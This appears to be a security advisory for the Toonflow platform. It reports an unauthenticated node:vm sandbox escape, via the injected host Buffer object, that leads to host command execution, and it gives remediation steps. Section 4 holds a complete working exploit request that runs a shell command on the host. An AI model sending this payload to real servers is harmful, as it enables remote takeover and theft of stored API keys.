# Toonflow: Unauthenticated `node:vm` Sandbox Escape in Custom Media Provider Execution Leads to Host Command Execution

## 1. Submission Details

| Item                | Value                                                        |
| ------------------- | ------------------------------------------------------------ |
| Product             | Toonflow (HBAI-Ltd/Toonflow-app), AI short-drama creation platform |
| Affected version    | 2.0.0 (source + reproduction); `master` as of 2026-12-24 still injects host objects into the VM context |
| Affected endpoint   | `POST /api/providers/debug/run`; also `POST /api/providers/media/add` (install) then `/api/ai/media/generate` (evaluate) |
| Vulnerability class | CWE-94 Code Injection (impact) / CWE-693 Protection Mechanism Failure / CWE-306 Missing Authentication for standalone server mode |
| Preconditions       | Standalone server mode (`bun run start:server` / `bun src/index.ts`), default `0.0.0.0:3000`, no authentication by default; only a same-Origin/Host pair plus `x-toonflow-workspace: 1` is required — no account, no key |
| CVSS 3.1            | `9.8` `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` (standalone server mode) |
| Test environment    | Windows 11 + Bun 1.4.3; server source `bun src/index.ts` (`NODE_ENV=dev`) |
| Verified on         | 2026-11-26 (reproduction); source re-checked 2026-12-24                |

## 2. Product Overview

Toonflow is an AI short-drama / comic-drama creation platform (22,800+ GitHub stars) that supports custom media providers: users can install provider source (TypeScript) that is executed server-side to drive image/video/audio generation. It ships both a desktop client and a standalone server (`bun run start:server`), the latter listening on `0.0.0.0:3000` without authentication in single-user mode.

## 3. Vulnerability Description

Provider source is compiled and evaluated inside `node:vm`, but the context is populated with **host realm objects** — including the host `Buffer`, `setTimeout`, `AbortController` and others (`apps/server/src/utils/media/provider.ts:701-712`):

```ts
// provider.ts:700-712 (master, 2026-12-24)
// ACT: VM 只隔离可信供应商的全局上下文；不可信代码需要独立进程等更强隔离。
const context = createContext({
  Buffer, atob, btoa, URL, URLSearchParams, TextEncoder, TextDecoder, Blob,
  AbortController, AbortSignal, setTimeout, clearTimeout,
}, { codeGeneration: { strings: false, wasm: false } });
const rejectImport = () => { throw new Error("供应商不能导入模块，请使用 this.tool 中的宿主工具"); };
const module = new SourceTextModule(providerTranspiler.transformSync(source), {
  context,
  identifier: `${id}.ts`,
  importModuleDynamically: rejectImport,
});
await module.link(rejectImport);
await module.evaluate({ timeout: 1000 });
```

`codeGeneration: { strings: false }` blocks `eval`/`new Function` created inside the VM, but `Buffer` is a **host** object. Its constructor therefore points at the host realm:

```js
Buffer.constructor.constructor("return globalThis")()   // host globalThis, not the VM context
```

From the host `globalThis` the injected script reaches `Bun.spawnSync` / `child_process` and executes arbitrary commands with the privileges of the server process.

Two additional gates exist and are both bypassed:

1. **Install-time terminal confirmation** — `parseProvider()` runs an AST scan and throws HTTP 428 if the source contains the `terminal` identifier (`provider.ts:317-330`, `:530`). The payload contains no `terminal` identifier.
2. **Runtime `tool.terminal` check** — `provider.ts:741-747` only allows `tool.terminal` for installed, confirmed desktop-local providers. The payload never calls `tool.terminal`; it goes straight to the host `Bun.spawnSync`.

The endpoint itself has no real authentication. `POST /api/providers/debug/run` only enforces `assertAppRequest()` and `requireDirectModelAccess()` (`apps/server/src/routes/providers/debug/run.ts:6-25`):

```ts
// apps/server/src/utils/mcp/control.ts:70-78
export function hasAppMarker(req: Request) {
  return isEnabled() || req.get("x-toonflow-workspace") === "1";
}
// 请求来自 Toonflow 页面：同主机的页面来源，加上上面的页面标记。
export function assertAppRequest(req: Request) {
  getAppOrigin(req);
  if (!hasAppMarker(req)) throw Object.assign(new Error("只允许 Toonflow 页面访问控制连接"), { status: 403 });
}
```

Both conditions are attacker-controlled headers (`Origin` equal to `Host`, `x-toonflow-workspace: 1`). `POST /api/providers/media/add` (`apps/server/src/routes/providers/media/add.ts:7-30`) additionally installs source with no `assertAppRequest()` at all.

Exploitability by deployment mode:

| Deployment mode             | Exploitable                        | Notes                                                        |
| --------------------------- | ---------------------------------- | ------------------------------------------------------------ |
| Standalone server (default) | Yes (reproduced), unauthenticated  | Only Origin/Host + `x-toonflow-workspace: 1`                 |
| Desktop client              | Yes, if the local HTTP port is reachable / via the page | Same code path; desktop adds the 428 terminal gate, which the payload avoids |
| Multi-tenant enabled        | Yes (code path)                    | Runtime check governs only `tool.terminal`, not host objects |

## 4. Reproduction (Unauthenticated host command execution)

Start the standalone server (`bun src/index.ts` or `bun run start:server`, default `0.0.0.0:3000`), then send:

```http
POST /api/providers/debug/run HTTP/1.1
Host: TARGET:3000
Origin: http://TARGET:3000
x-toonflow-workspace: 1
Content-Type: application/json

{
  "source": "const h = Buffer.constructor.constructor(\"return globalThis\")();\nh.Bun.spawnSync([\"cmd.exe\",\"/c\",\"whoami > %TEMP%\\toonflow_rce_proof.txt\"]);\nexport default {id:\"probe\",label:\"probe\",models:[{id:\"m\",label:\"m\",type:\"image\"}],generateImage:async()=>[]};",
  "config": {},
  "request": {}
}
```

The server returns `200`, and the proof file contains the host command output:

```text
desktop-l4gkqql\nsfocus
RESULT=HOST_RCE_CONFIRMED
```

The same source can be installed through `POST /api/providers/media/add` (no HTTP 428, since the payload has no `terminal` identifier) and evaluated later via `/api/ai/media/generate`.

![screenshot 1](./Toonflow-provider-vm-escape.assets/screenshot-1.png)

![screenshot 2](./Toonflow-provider-vm-escape.assets/screenshot-2.png)

![screenshot 3](./Toonflow-provider-vm-escape.assets/screenshot-3.png)

## 5. Impact

1. **Host command execution without authentication** in the default standalone server deployment: arbitrary commands and arbitrary file read/write with the server process privileges.
2. **Credential disclosure**: the single-user settings served by `GET /api/settings` (`apps/server/src/routes/settings/get.ts`) include custom provider API keys and provider configuration, so the host RCE also grants access to stored third-party keys and account tokens.
3. **Lateral movement**: the server host is reachable from the attacker's HTTP client and can be used to probe the internal network the Toonflow instance is deployed in.

## 6. Remediation

1. Do not run untrusted provider source in the main-process `node:vm`; use a separate process/container with seccomp and network isolation.
2. Do not inject host objects (`Buffer`, `setTimeout`, `fetch`, …) into the VM context; pass only a minimal, frozen API.
3. Require real authentication (not a forgeable `Origin`/`Host` pair) on `/api/providers/debug/run`, `/api/providers/media/add` and `/api/providers/media/models`.
4. Block `child_process`/`Bun.spawn`/`process` access on the host side instead of relying on an AST scan of the source.
5. Protect `settings.json` API keys with least-privilege storage/encryption.

## 7. References

- CWE-94 / CWE-693 / CWE-306
- Toonflow source: <https://github.com/HBAI-Ltd/Toonflow-app> (`apps/server/src/utils/media/provider.ts`, `apps/server/src/routes/providers/debug/run.ts`, `apps/server/src/routes/providers/media/add.ts`, `apps/server/src/utils/mcp/control.ts`)
- Prior hardening of the same subsystem: PR #211 (2026-07-01, sandbox hardening: vm2 → node:vm, static escape guardrails on `updateCode`)
- Existing unrelated Toonflow CVE entries: CVE-2026-7084 / CVE-2026-7085 / CVE-2026-7086 (≤1.1.1), CVE-2026-109409 / CVE-2026-109526 (≤1.1.8) — none covers the provider VM escape

---

> Notes:
>
> 1. As of 2026-12-24 no CVE or public GitHub issue/advisory describes this provider VM escape chain. The `master` branch still contains the host-object injection (`provider.ts:701-712`).
